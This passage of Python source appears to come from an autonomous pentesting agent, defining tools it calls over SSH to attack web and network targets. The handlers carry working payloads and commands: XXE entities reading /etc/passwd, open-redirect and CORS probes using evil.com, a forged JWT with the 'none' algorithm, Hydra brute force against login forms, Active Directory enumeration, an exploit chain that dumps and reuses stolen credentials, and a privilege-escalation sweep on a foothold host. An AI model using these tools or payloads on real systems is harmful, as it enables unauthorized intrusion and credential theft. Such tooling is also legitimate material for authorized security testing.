            if not zap.is_available():
                return False, "ZAP not running."
            result = zap.full_scan(target)
            return True, zap.format_for_agent(result.get("alerts", {}))
        except Exception as e:
            return False, f"ZAP error: {e}"

    def _tool_zap_spider(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        try:
            from agenticscanner.tools.zap_tool import ZAPScanner
            zap = ZAPScanner(
                base_url=os.environ.get("ZAP_API_URL", "http://localhost:8080"),
                api_key=os.environ.get("ZAP_API_KEY", ""),
            )
            if not zap.is_available():
                return False, "ZAP not running."
            result = zap.spider_scan(target)
            urls = result.get("urls", [])
            return True, f"Spider found {len(urls)} URLs:\n" + "\n".join(urls[:50])
        except Exception as e:
            return False, f"ZAP spider error: {e}"

    def _tool_zap_alerts(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        try:
            from agenticscanner.tools.zap_tool import ZAPScanner
            zap = ZAPScanner(
                base_url=os.environ.get("ZAP_API_URL", "http://localhost:8080"),
                api_key=os.environ.get("ZAP_API_KEY", ""),
            )
            if not zap.is_available():
                return False, "ZAP not running."
            return True, zap.format_for_agent(zap.get_alerts_summary(target))
        except Exception as e:
            return False, f"ZAP alerts error: {e}"

    def _tool_burp_scan(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        try:
            from agenticscanner.tools.burp_tool import BurpScanner
            burp = BurpScanner(
                base_url=os.environ.get("BURP_API_URL", "http://localhost:1337"),
                api_key=os.environ.get("BURP_API_KEY", ""),
            )
            if not burp.is_available():
                return False, "Burp not running."
            result = burp.start_scan(target)
            if "error" in result:
                return False, result["error"]
            task_id = result["task_id"]
            burp.wait_for_scan(task_id, timeout=600)
            return True, burp.format_for_agent(burp.get_issues_summary(task_id))
        except Exception as e:
            return False, f"Burp error: {e}"

    # -- Meta --
    def _tool_add_finding(self, args: dict) -> tuple[bool, str]:
        """Save a finding to the engine KB — used from multi_tool context."""
        engine = getattr(self, '_engine_ref', None)
        if not engine:
            return True, "Finding recorded (no engine reference)."
        new_cat = args.get("category", "unknown").lower().strip()
        new_url = (args.get("url") or "").lower().strip()
        new_title = (args.get("title") or "").lower().strip()
        norm_url = new_url.split("?")[0] if "?" in new_url else new_url
        for ef in engine.kb.findings:
            ec = ef.category.lower().strip()
            eu = (ef.url or "").lower().strip().split("?")[0]
            if ec == new_cat and eu == norm_url:
                return False, f"DUPLICATE BLOCKED: {new_cat} finding for {norm_url} already recorded."
            if ef.title.lower().strip() == new_title:
                return False, f"DUPLICATE BLOCKED: finding with title '{ef.title}' already recorded."
        finding = Finding(
            id=f"F{len(engine.kb.findings)+1:03d}",
            severity=args.get("severity", "info"),
            category=new_cat,
            title=args.get("title", ""),
            description=args.get("description", ""),
            evidence=args.get("evidence", "")[:500],
            url=args.get("url", ""),
            tool_used="multi_tool",
            timestamp=datetime.now().isoformat(),
        )
        engine.kb.findings.append(finding)
        print(f"\n[MULTI-TOOL] [{finding.severity.upper()}] {finding.title}")
        return True, f"Finding saved: [{finding.severity}] {finding.title}"

    def _tool_add_note(self, args: dict) -> tuple[bool, str]:
        return True, "Note added."

    def _tool_finish(self, args: dict) -> tuple[bool, str]:
        return True, args.get("summary", "Pentest complete.")

    # ═══════════════════════════════════════════════════════════════
    # NEW TOOL HANDLERS (Gaps C1-C7, H1-H17, M1-M7)
    # ═══════════════════════════════════════════════════════════════

    # -- C3: CSRF Testing --
    def _tool_csrf_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        # Check for CSRF protections
        out, err, code = self._ssh(f"curl -s -i {self._sanitize_shell_arg(url)}", timeout=20)
        resp = out or err
        resp_lower = resp.lower()
        issues = []
        # Check for CSRF tokens in forms
        has_csrf_token = any(t in resp_lower for t in [
            'csrf', '_token', 'authenticity_token', 'csrfmiddlewaretoken',
            '__requestverificationtoken', 'antiforgery'
        ])
        has_form = '<form' in resp_lower
        # Check SameSite cookie attribute
        has_samesite = 'samesite' in resp_lower
        if has_form and not has_csrf_token:
            issues.append("[!!!] CSRF VULNERABILITY - Form found WITHOUT CSRF token!")
            issues.append(f"URL: {url}")
            issues.append("Impact: Attacker can forge requests on behalf of authenticated users")
        if 'set-cookie' in resp_lower and not has_samesite:
            issues.append("[!!] Missing SameSite cookie attribute - CSRF risk increased")
        # Check for state-changing methods without protection
        if not issues:
            # Try sending POST without any token
            out2, err2, code2 = self._ssh(
                f"curl -s -i -X POST -d 'test=1' -H 'Origin: https://evil.com' {self._sanitize_shell_arg(url)}", timeout=15)
            resp2 = out2 or err2
            if '200' in resp2[:50] or '302' in resp2[:50]:
                issues.append("[!] POST request accepted without CSRF token (might be vulnerable)")
        if issues:
            return True, self._truncate("\n".join(issues))
        return True, f"[*] CSRF protections appear to be in place for {url}"


    def _tool_cors_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        # Test multiple origins for CORS misconfiguration
        origins = [
            "https://evil.com",
            "https://attacker.com",
            "null",
            f"https://{url.split('/')[2]}.evil.com" if '/' in url else "https://evil.com",
        ]
        results = []
        for origin in origins:
            out, err, code = self._ssh(
                f"curl -s -i -H 'Origin: {origin}' {self._sanitize_shell_arg(url)}", timeout=15)
            resp = out or err
            resp_lower = resp.lower()
            if "access-control-allow-origin" in resp_lower:
                if origin.lower() in resp_lower or "*" in resp_lower:
                    creds = "access-control-allow-credentials: true" in resp_lower
                    results.append(f"[!!!] CORS MISCONFIGURATION!\nOrigin: {origin}\nReflected: YES\nCredentials: {creds}\n")
                    if creds:
                        results.append("CRITICAL: Credentials allowed with reflected origin!")
        if results:
            return True, self._truncate("\n".join(results))
        return True, "[*] CORS properly configured - no misconfiguration found."


    def _tool_ssl_test(self, args: dict) -> tuple[bool, str]:
        """Test SSL/TLS configuration."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        host = self._sanitize_shell_arg(target.replace("https://", "").replace("http://", "").split("/")[0])
        # Use nmap ssl scripts + openssl
        out, err, code = self._ssh(
            f"nmap --script ssl-enum-ciphers,ssl-cert -p 443 {host} 2>/dev/null || "
            f"echo '---FALLBACK---' && openssl s_client -connect {host}:443 -brief </dev/null 2>&1 | head -30",
            timeout=60)
        result = out or err or ""
        analysis = []
        if "SSLv3" in result or "TLSv1.0" in result:
            analysis.append("[!!!] WEAK SSL: SSLv3 or TLSv1.0 supported!")
        if "TLSv1.1" in result and "TLSv1.2" not in result:
            analysis.append("[!] TLSv1.1 only - should support TLSv1.2+")
        if "RC4" in result or "DES" in result or "NULL" in result:
            analysis.append("[!] Weak cipher suites detected!")
        if "expired" in result.lower():
            analysis.append("[!!!] SSL Certificate EXPIRED!")
        if "self-signed" in result.lower() or "self signed" in result.lower():
            analysis.append("[!] Self-signed certificate detected!")
        if not analysis:
            analysis.append("[*] SSL/TLS configuration appears reasonable.")
        return True, "\n".join(analysis) + f"\n\n{self._truncate(result)}"

    # -- C6: Open Redirect Testing --
    def _tool_open_redirect_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "url")
        import urllib.parse
        # Multiple redirect payloads for bug bounty
        payloads = [
            "https://evil.com",
            "//evil.com",
            "/\\evil.com",
            "https://evil.com%00",
            "https://evil.com%23",
            "////evil.com",
            "https:///evil.com",
            "//%2F/evil.com",
        ]
        for payload in payloads:
            encoded = urllib.parse.quote(payload, safe='')
            test_url = f"{url}?{param}={encoded}" if '?' not in url else f"{url}&{param}={encoded}"
            out, err, code = self._ssh(
                f"curl -s -i -L --max-redirs 0 {self._sanitize_shell_arg(test_url)}", timeout=15)
            resp = (out or err).lower()
            if "location:" in resp:
                import re as _re
                loc = _re.search(r"location:\s*(.+)", resp)
                if loc and "evil.com" in loc.group(1).lower():
                    return True, self._truncate(
                        f"[!!!] OPEN REDIRECT CONFIRMED!\n"
                        f"Payload: {payload}\n"
                        f"Redirect to: {loc.group(1).strip()}\n"
                        f"URL: {test_url}")
        return True, f"[*] No open redirect found on {url} param={param}"


    def _tool_idor_test(self, args: dict) -> tuple[bool, str]:
        """Test for Insecure Direct Object Reference."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "id")
        cookie = self._get_cookie_flag()
        auth = self._get_auth_header_flags()
        
        # Test sequential IDs
        results = []
        responses = {}
        for test_id in ["1", "2", "100", "999", "0", "-1"]:
            test_url = f"{url}?{param}={test_id}" if "?" not in url else f"{url}&{param}={test_id}"
            out, err, code = self._ssh(
                f"curl -s -o /dev/null -w '%{{http_code}}:%{{size_download}}' {self._sanitize_shell_arg(test_url)}{cookie}{auth}",
                timeout=15)
            resp = out or err or ""
            responses[test_id] = resp
            results.append(f"  ID={test_id}: {resp}")
        
        # Analyze
        unique_responses = set(responses.values())
        if len(unique_responses) > 2:
            results.insert(0, "[!] POTENTIAL IDOR - Different responses for different IDs!")
        else:
            results.insert(0, "[*] Responses appear uniform - IDOR less likely.")
        
        return True, "\n".join(results)

    # -- C1/H9: JWT Testing --
    def _tool_jwt_test(self, args: dict) -> tuple[bool, str]:
        """Test JWT token for common vulnerabilities."""
        token = args.get("token", "")
        url = self._validate_url(args.get("url", "")) if args.get("url") else ""
        
        if not token and url:
            # Try to extract JWT from response
            out, err, code = self._ssh(f"curl -s -I {self._sanitize_shell_arg(url)}", timeout=15)
            resp = out or err or ""
            import re as _re
            jwt_match = _re.search(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+', resp)
            if jwt_match:
                token = jwt_match.group(0)
        
        if not token:
            return True, "[*] No JWT token found or provided."
        
        results = [f"[*] Testing JWT: {token[:50]}..."]
        
        # Decode header and payload (base64)
        parts = token.split(".")
        if len(parts) != 3:
            return True, "[*] Invalid JWT format (not 3 parts)."
        
        import base64
        try:
            # Decode header
            header_b64 = parts[0] + "=" * (4 - len(parts[0]) % 4)
            header = base64.urlsafe_b64decode(header_b64).decode("utf-8", errors="replace")
            results.append(f"Header: {header}")
            
            # Check alg:none
            if '"alg":"none"' in header.lower().replace(" ", "") or '"alg":"None"' in header:
                results.append("[!!!] CRITICAL: Algorithm 'none' vulnerability!")
            if '"hs256"' in header.lower():
                results.append("[!] HS256 used - check for algorithm confusion attack (HS256→RS256)")
            
            # Decode payload
            payload_b64 = parts[1] + "=" * (4 - len(parts[1]) % 4)
            payload = base64.urlsafe_b64decode(payload_b64).decode("utf-8", errors="replace")
            results.append(f"Payload: {payload}")
            
            # Check expiration
            import json as _json
            try:
                payload_data = _json.loads(payload)
                exp = payload_data.get("exp")
                if exp:
                    import time as _time
                    if exp < _time.time():
                        results.append("[!] Token EXPIRED!")
                    else:
                        results.append(f"[*] Expires: {datetime.fromtimestamp(exp).isoformat()}")
                else:
                    results.append("[!] No expiration (exp) claim - token never expires!")
                
                if "admin" in str(payload_data).lower() or "role" in str(payload_data).lower():
                    results.append("[!] Privilege-related claims found - test for privilege escalation")
            except Exception:
                pass
                
        except Exception as e:
            results.append(f"[*] Decode error: {e}")
        
        # Test none algorithm attack
        none_token = base64.urlsafe_b64encode(b'{"alg":"none","typ":"JWT"}').decode().rstrip("=")
        none_jwt = f"{none_token}.{parts[1]}."
        if url:
            out, err, code = self._ssh(
                f"curl -s -o /dev/null -w '%{{http_code}}' -H 'Authorization: Bearer {none_jwt}' {self._sanitize_shell_arg(url)}",
                timeout=15)
            resp = out or err or ""
            if "200" in resp or "30" in resp:
                results.append(f"[!!!] CRITICAL: 'none' algorithm accepted! Status: {resp}")
            else:
                results.append(f"[*] 'none' alg rejected (status: {resp})")
        
        return True, "\n".join(results)

    # -- C2: Brute Force (wire Hydra) --
    def _tool_hydra_brute(self, args: dict) -> tuple[bool, str]:
        """Brute force credentials using Hydra."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        service = self._sanitize_shell_arg(args.get("service", "http-post-form"))
        userlist = args.get("userlist", "/usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt")
        passlist = args.get("passlist", "/usr/share/wordlists/rockyou.txt")
        form_path = args.get("form_path", "")
        form_data = args.get("form_data", "")
        fail_string = args.get("fail_string", "Invalid")
        
        if "http" in service and form_path:
            target_str = f"{target}{form_path}:{form_data}:{fail_string}"
            out, err, code = self._ssh(
                f"hydra -L {userlist} -P {passlist} {target} {service} '{target_str}' "
                f"-t 4 -f -V 2>/dev/null | tail -30",
                timeout=300)
        else:
            out, err, code = self._ssh(
                f"hydra -L {userlist} -P {passlist} {target} {service} -t 4 -f 2>/dev/null | tail -30",
                timeout=300)
        
        result = out or err or "hydra not available or no results"
        if "successfully completed" in result.lower() or "login:" in result.lower():
            result = f"[!!!] CREDENTIALS FOUND!\n{result}"
        return True, self._truncate(result)

    # -- Network Pentest Tools --
    def _tool_smb_enum(self, args: dict) -> tuple[bool, str]:
        """Enumerate SMB shares, users, groups via enum4linux-ng."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        mode = args.get("mode", "full")  # full, shares, users
        san_target = self._sanitize_shell_arg(target)
        if mode == "shares":
            cmd = f"enum4linux-ng -S {san_target} 2>/dev/null || enum4linux -S {san_target} 2>/dev/null || smbclient -L {san_target} -N 2>/dev/null"
        elif mode == "users":
            cmd = f"enum4linux-ng -U {san_target} 2>/dev/null || enum4linux -U {san_target} 2>/dev/null"
        else:
            cmd = f"enum4linux-ng -A {san_target} 2>/dev/null || enum4linux -a {san_target} 2>/dev/null"
        out, err, code = self._ssh(cmd, timeout=300)
        return True, self._truncate(out or err or "enum4linux not available")

    def _tool_snmp_enum(self, args: dict) -> tuple[bool, str]:
        """Enumerate SNMP services on target."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        community = args.get("community", "public")
        community = re.sub(r'[^a-zA-Z0-9_-]', '', community)  # sanitize
        san_target = self._sanitize_shell_arg(target)
        results = []
        # snmpwalk
        out, err, code = self._ssh(
            f"snmpwalk -v2c -c {community} {san_target} 2>/dev/null | head -100",
            timeout=60)
        if out:
            results.append(f"=== SNMP Walk (community: {community}) ===\n{out}")
        # onesixtyone for community string brute
        out2, _, _ = self._ssh(
            f"onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt {san_target} 2>/dev/null",
            timeout=60)
        if out2:
            results.append(f"=== Community Brute ===\n{out2}")
        return True, self._truncate("\n".join(results) or "No SNMP response — service may not be running")

    def _tool_ldap_enum(self, args: dict) -> tuple[bool, str]:
        """Enumerate LDAP directory information."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        base_dn = args.get("base_dn", "")
        base_dn = re.sub(r'[^a-zA-Z0-9=,. -]', '', base_dn)  # sanitize
        san_target = self._sanitize_shell_arg(target)
        results = []
        # Anonymous LDAP bind
        if base_dn:
            out, err, code = self._ssh(
                f"ldapsearch -x -H ldap://{san_target} -b {self._sanitize_shell_arg(base_dn)} 2>/dev/null | head -200",
                timeout=60)
        else:
            out, err, code = self._ssh(
                f"ldapsearch -x -H ldap://{san_target} -s base namingContexts 2>/dev/null | head -100",
                timeout=60)
        results.append(out or err or "")
        # Try nmap LDAP scripts
        out2, _, _ = self._ssh(
            f"nmap -p 389,636 --script ldap-rootdse,ldap-search {san_target} 2>/dev/null | head -100",
            timeout=120)
        if out2:
            results.append(f"=== Nmap LDAP Scripts ===\n{out2}")
        return True, self._truncate("\n".join(results) or "LDAP not available on target")

    def _tool_ad_enum(self, args: dict) -> tuple[bool, str]:
        """Active Directory enumeration (users, Kerberos, BloodHound)."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        domain = args.get("domain", "")
        domain = re.sub(r'[^a-zA-Z0-9.-]', '', domain)  # sanitize
        san_target = self._sanitize_shell_arg(target)
        results = []
        # Kerbrute user enumeration
        if domain:
            out, _, _ = self._ssh(
                f"kerbrute userenum --dc {san_target} -d {domain} "
                f"/usr/share/seclists/Usernames/xato-net-10-million-usernames-dup.txt 2>/dev/null | head -50",
                timeout=120)
            if out:
                results.append(f"=== Kerbrute User Enum ===\n{out}")
        # rpcclient anonymous session
        out2, _, _ = self._ssh(
            f"rpcclient -U '' -N {san_target} -c 'enumdomusers;enumdomgroups;getdompwinfo' 2>/dev/null | head -100",
            timeout=60)
        if out2:
            results.append(f"=== RPC Enum ===\n{out2}")
        # crackmapexec SMB
        out3, _, _ = self._ssh(
            f"crackmapexec smb {san_target} 2>/dev/null | head -20",
            timeout=60)
        if out3:
            results.append(f"=== CrackMapExec ===\n{out3}")
        return True, self._truncate("\n".join(results) or "AD enumeration tools not available")

    # -- H1: GraphQL Introspection --
    def _tool_graphql_test(self, args: dict) -> tuple[bool, str]:
        """Test GraphQL endpoint for introspection, batch queries, subscriptions, and common vulnerabilities."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        cookie = self._get_cookie_flag()
        auth = self._get_auth_header_flags()
        
        # Test common GraphQL endpoints
        endpoints = [url] if "graphql" in url.lower() else [
            f"{url}/graphql", f"{url}/graphiql", f"{url}/api/graphql",
            f"{url}/v1/graphql", f"{url}/query",
        ]
        
        introspection_query = '{"query":"{ __schema { types { name fields { name type { name } } } } }"}'
        
        results = []
        gql_endpoint = None
        for ep in endpoints:
            out, err, code = self._ssh(
                f"curl -s -X POST {self._sanitize_shell_arg(ep)} -H 'Content-Type: application/json' "
                f"-d {self._sanitize_shell_arg(introspection_query)}{cookie}{auth} 2>/dev/null | head -200",
                timeout=20)
            resp = out or err or ""
            if "__schema" in resp or "__type" in resp:
                results.append(f"[!!!] GraphQL INTROSPECTION ENABLED at {ep}!")
                results.append(resp[:2000])
                gql_endpoint = ep
                break
            elif "graphql" in resp.lower() or "query" in resp.lower():
                results.append(f"[*] GraphQL endpoint found at {ep} but introspection may be disabled.")
                gql_endpoint = ep

        if gql_endpoint:
            # Test batch query DoS (query batching / alias-based)
            batch_query = '[{"query":"{ __typename }"},{"query":"{ __typename }"},{"query":"{ __typename }"}]'
            out_b, _, _ = self._ssh(
                f"curl -s -X POST {self._sanitize_shell_arg(gql_endpoint)} -H 'Content-Type: application/json' "
                f"-d {self._sanitize_shell_arg(batch_query)}{cookie}{auth} 2>/dev/null | head -100",
                timeout=15)
            resp_b = out_b or ""
            if "__typename" in resp_b and resp_b.count("__typename") >= 2:
                results.append("[!] GraphQL BATCH QUERIES accepted — potential DoS/rate-limit bypass")

            # Test deeply nested query (resource exhaustion)
            nested = '{"query":"{ __schema { types { fields { type { fields { type { name } } } } } } }"}'
            out_n, _, _ = self._ssh(
                f"curl -s -X POST {self._sanitize_shell_arg(gql_endpoint)} -H 'Content-Type: application/json' "
                f"-d {self._sanitize_shell_arg(nested)}{cookie}{auth} 2>/dev/null | head -50",
                timeout=15)
            resp_n = out_n or ""
            if "error" not in resp_n.lower() and len(resp_n) > 50:
                results.append("[!] Deep nested query accepted — no query depth limit detected")

            # Test GraphQL subscriptions (WebSocket upgrade at GraphQL endpoint)
            sub_url = gql_endpoint.replace("http://", "ws://").replace("https://", "wss://")
            out_s, _, _ = self._ssh(
                f"curl -s -i -H 'Upgrade: websocket' -H 'Connection: Upgrade' "
                f"-H 'Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==' "
                f"-H 'Sec-WebSocket-Version: 13' "
                f"-H 'Sec-WebSocket-Protocol: graphql-ws' "
                f"{self._sanitize_shell_arg(gql_endpoint)} 2>/dev/null | head -20",
                timeout=10)
            resp_s = out_s or ""
            if "101" in resp_s or "switching" in resp_s.lower():
                results.append(f"[!] GraphQL SUBSCRIPTIONS active (WebSocket) at {gql_endpoint}")
                results.append("[*] Test subscription auth separately for data leakage")

        return True, "\n".join(results) if results else "[*] No GraphQL endpoints found."

    # -- gRPC Reflection Testing --
    def _tool_grpc_test(self, args: dict) -> tuple[bool, str]:
        """Test gRPC endpoints for reflection and common security issues."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        port = args.get("port", "50051")
        safe_target = self._sanitize_shell_arg(target)
        safe_port = int(port) if str(port).isdigit() else 50051
        results = []

        # Check if grpcurl is available
        has_grpcurl, _, _ = self._ssh("which grpcurl 2>/dev/null", timeout=5)
        if has_grpcurl and has_grpcurl.strip():
            # Test gRPC reflection (lists all services)
            out, err, _ = self._ssh(
                f"grpcurl -plaintext {safe_target}:{safe_port} list 2>&1 | head -50",
                timeout=15)
            resp = out or err or ""
            if resp and "error" not in resp.lower() and "failed" not in resp.lower():
                results.append(f"[!!!] gRPC REFLECTION ENABLED at {target}:{safe_port}!")
                results.append(f"Services: {resp.strip()[:500]}")
                # Describe each service
                for svc in resp.strip().split("\n")[:5]:
                    svc = svc.strip()
                    if svc and not svc.startswith("grpc.reflection"):
                        desc_out, _, _ = self._ssh(
                            f"grpcurl -plaintext {safe_target}:{safe_port} describe {self._sanitize_shell_arg(svc)} 2>&1 | head -30",
                            timeout=10)
                        if desc_out:
                            results.append(f"\n[*] Service {svc}:\n{desc_out.strip()[:300]}")
            elif "connection refused" in resp.lower():
                results.append(f"[*] No gRPC service at {target}:{safe_port}")
            else:
                results.append(f"[*] gRPC reflection disabled at {target}:{safe_port} (good)")
        else:
            # Fallback: just probe the port
            out, _, _ = self._ssh(
                f"echo -ne '\\x00\\x00\\x00\\x00\\x00' | timeout 3 nc -w3 {safe_target} {safe_port} 2>&1 | head -5",
                timeout=10)
            if out and "PRI" not in out:
                results.append(f"[*] Port {safe_port} responds — install grpcurl for gRPC testing")
            else:
                results.append(f"[*] grpcurl not found — install with: go install github.com/fullstorydev/grpcurl/cmd/grpcurl@latest")

        return True, "\n".join(results)

    # -- H5: XXE Testing --
    def _tool_xxe_test(self, args: dict) -> tuple[bool, str]:
        """Test for XML External Entity injection."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        cookie = self._get_cookie_flag()
        
        xxe_payloads = [
            # Basic XXE
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            # XXE via parameter entity
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % pe SYSTEM "file:///etc/passwd">%pe;]><foo>test</foo>',
        ]
        
        results = []
        for payload in xxe_payloads:
            safe_payload = self._sanitize_shell_arg(payload)
            out, err, code = self._ssh(
                f"curl -s -X POST {self._sanitize_shell_arg(url)} -H 'Content-Type: application/xml' "
                f"-d {safe_payload}{cookie} 2>/dev/null",
                timeout=20)
            resp = out or err or ""
            if any(ind in resp for ind in ["root:", "/bin/bash", "daemon:"]):
                results.append(f"[!!!] XXE CONFIRMED - File disclosure!")
                results.append(f"Payload: {payload[:100]}")
                results.append(resp[:1000])
                return True, "\n".join(results)
            elif "error" not in resp.lower() and len(resp) > 10:
                results.append(f"[*] XML accepted, response: {resp[:200]}")
        
        return True, "\n".join(results) if results else "[*] XXE not detected or XML not accepted."

    # -- H4: File Upload Testing --
    def _tool_execute_exploit_chain(self, args: dict) -> tuple[bool, str]:
        """Agent-callable: deepen a CONFIRMED vuln into a full chain (e.g. sqli -> dump -> extract
        credentials -> login with them). The agent decides WHEN to call this — it stays an operator,
        the system just runs the multi-step escalation deterministically and reuses recovered creds."""
        eng = getattr(self, "_engine_ref", None)
        chain = getattr(eng, "_exploit_chain", None) if eng else None
        if not eng or not chain or not hasattr(chain, "execute_chain"):
            return False, "ExploitChain not available."
        url = args.get("url") or args.get("target") or ""
        category = (args.get("category") or "").lower().strip()
        # find the matching CONFIRMED finding (by category/url), else the most recent chainable one.
        finding = None
        _CHAINABLE = ("sqli", "lfi", "ssrf", "idor")
        for f in list(getattr(eng.kb, "findings", [])):
            fc = (getattr(f, "category", "") or "").lower()
            fu = getattr(f, "url", "") or ""
            if (not category or fc == category) and (not url or url in fu or fu in url):
                finding = f
                break
        if finding is None:
            for f in reversed(list(getattr(eng.kb, "findings", []))):
                if (getattr(f, "category", "") or "").lower() in _CHAINABLE:
                    finding = f
                    break
        cat = category or (getattr(finding, "category", "") or "sqli")
        turl = url or (getattr(finding, "url", "") or getattr(eng, "target", "") or "")
        if not turl:
            return False, "ERROR: need a url/target (or a confirmed finding to chain from)."
        fdict = {"category": cat, "url": turl,
                 "evidence": (getattr(finding, "evidence", "") or "") if finding else ""}

        async def _exec(tool_name, targs):
            try:
                _ok, _out = self.execute(tool_name, targs or {})
                return _out or ""
            except Exception as _e:
                return f"[chain-exec error: {_e}]"

        try:
            results = eng._run_async(chain.execute_chain(fdict, _exec), timeout=360)
        except Exception as e:
            return False, f"[exploit-chain] failed: {e}"
        if not results:
            return True, (f"[exploit-chain] no chain steps for '{cat}' on {turl} "
                          f"(not a chainable category, or no next step available).")
        got_creds = any(r.get("extracted_data", {}).get("credentials") for r in results)
        lines = [f"[exploit-chain] {cat} on {turl}: executed {len(results)} step(s)."]
        for r in results:
            lines.append(f"  - {r.get('step', '')}: {str(r.get('summary', ''))[:160]}")
        if got_creds:
            lines.append("[!!!] credentials extracted by the chain and reused in the login step.")
        return True, "\n".join(lines)

    def _tool_net_discover(self, args: dict) -> tuple[bool, str]:
        """Internal-network host discovery: nmap -sn (ping/ARP sweep) across a CIDR/range to enumerate
        LIVE hosts — the first step of a Nessus-style internal sweep after reaching a network. Gated
        to RFC1918 private ranges by default (set INTERNAL_SCAN_ALLOW_PUBLIC=true for an authorized
        public range). Follow up with nmap_scan per host, then service->CVE mapping."""
        import os as _os
        import ipaddress as _ipaddr
        target = (args.get("target") or args.get("cidr") or args.get("range") or "").strip()
        if not target:
            return False, "ERROR: provide a CIDR/range, e.g. {\"target\":\"192.168.1.0/24\"}"
        if not re.fullmatch(r"[0-9a-fA-F:.\-/ ,]+", target):
            return False, "ERROR: target must be an IP / CIDR / range (no hostnames for a sweep)."
        allow_public = _os.getenv("INTERNAL_SCAN_ALLOW_PUBLIC", "false").lower() in ("true", "1", "yes")
        try:
            first = target.replace(",", " ").split()[0].split("-")[0]
            net = _ipaddr.ip_network(first if "/" in first else first + "/32", strict=False)
            is_private = net.is_private
        except Exception:
            is_private = False
        if not is_private and not allow_public:
            return False, (f"[net_discover] '{target}' is not an RFC1918 private range — internal sweeps "
                           f"are gated to private ranges. Set INTERNAL_SCAN_ALLOW_PUBLIC=true to authorize "
                           f"an external range.")
        safe = self._sanitize_shell_arg(target)
        out, _e, _c = self._ssh(
            f"nmap -sn -n -T4 --min-parallelism 10 {safe} -oG - 2>/dev/null", timeout=180)
        hosts = []
        for line in (out or "").splitlines():
            if "Status: Up" in line or "Up" in line:
                m = re.search(r"Host:\s*([0-9a-fA-F:.]+)", line)
                if m:
                    hosts.append(m.group(1))
        if not hosts:
            fp, _fe, _fc = self._ssh(f"fping -a -g {safe} 2>/dev/null | head -256", timeout=120)
            hosts = [l.strip() for l in (fp or "").splitlines() if re.fullmatch(r"[0-9.]+", l.strip())]
        hosts = list(dict.fromkeys(hosts))
        if hosts:
            return True, (f"[net_discover] {len(hosts)} live host(s) on {target}:\n"
                          + "\n".join(f"  {h}" for h in hosts[:128])
                          + "\n\nNext: nmap_scan each host (-sV) for services, then let CVE mapping run.")
        return True, (f"[net_discover] no live hosts on {target} (hosts may block ping — try nmap_scan "
                      f"directly on a suspected host with -Pn).")

    def _tool_privesc_enum(self, args: dict) -> tuple[bool, str]:
        """Post-exploitation Linux privilege-escalation enumeration on a FOOTHOLD. Given creds (or a
        key already trusted by Kali), it runs a read-only high-ROI privesc sweep ON the target via
        Kali->target SSH (sudo -l, SUID/SGID, capabilities, cron, writable sensitive files, kernel)
        and surfaces the RED flags to triage first. AUTHORIZED targets only."""
        host = (args.get("host") or args.get("target") or "").strip()
        user = (args.get("user") or args.get("username") or "").strip()
        password = args.get("password", "")
        if not host or not user:
            return False, "ERROR: need host + user (and password, or a key Kali already trusts)."
        if not re.fullmatch(r"[0-9a-zA-Z:._\-]+", host) or not re.fullmatch(r"[0-9a-zA-Z._\-]+", user):
            return False, "ERROR: invalid host or user."
        sweep = (
            "echo '== id =='; id; "
            "echo '== sudo =='; sudo -n -l 2>/dev/null; "
            "echo '== SUID =='; find / -perm -4000 -type f 2>/dev/null | head -40; "
            "echo '== caps =='; getcap -r / 2>/dev/null | head -20; "
            "echo '== cron =='; cat /etc/crontab 2>/dev/null; ls -la /etc/cron.d 2>/dev/null; "
            "echo '== writable =='; find /etc -writable -type f 2>/dev/null | head -20; "
            "ls -la /etc/passwd /etc/shadow 2>/dev/null; "
            "echo '== kernel =='; uname -a; cat /etc/os-release 2>/dev/null | head -2"
        )
        ref = f"{user}@{host}"
        if password:
            cmd = (f"sshpass -p {self._sanitize_shell_arg(password)} ssh -o StrictHostKeyChecking=no "
                   f"-o ConnectTimeout=12 {self._sanitize_shell_arg(ref)} {self._sanitize_shell_arg(sweep)}")
        else:
            cmd = (f"ssh -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=12 "
                   f"{self._sanitize_shell_arg(ref)} {self._sanitize_shell_arg(sweep)}")
        out, err, _c = self._ssh(cmd, timeout=90)
        raw = out or err or ""
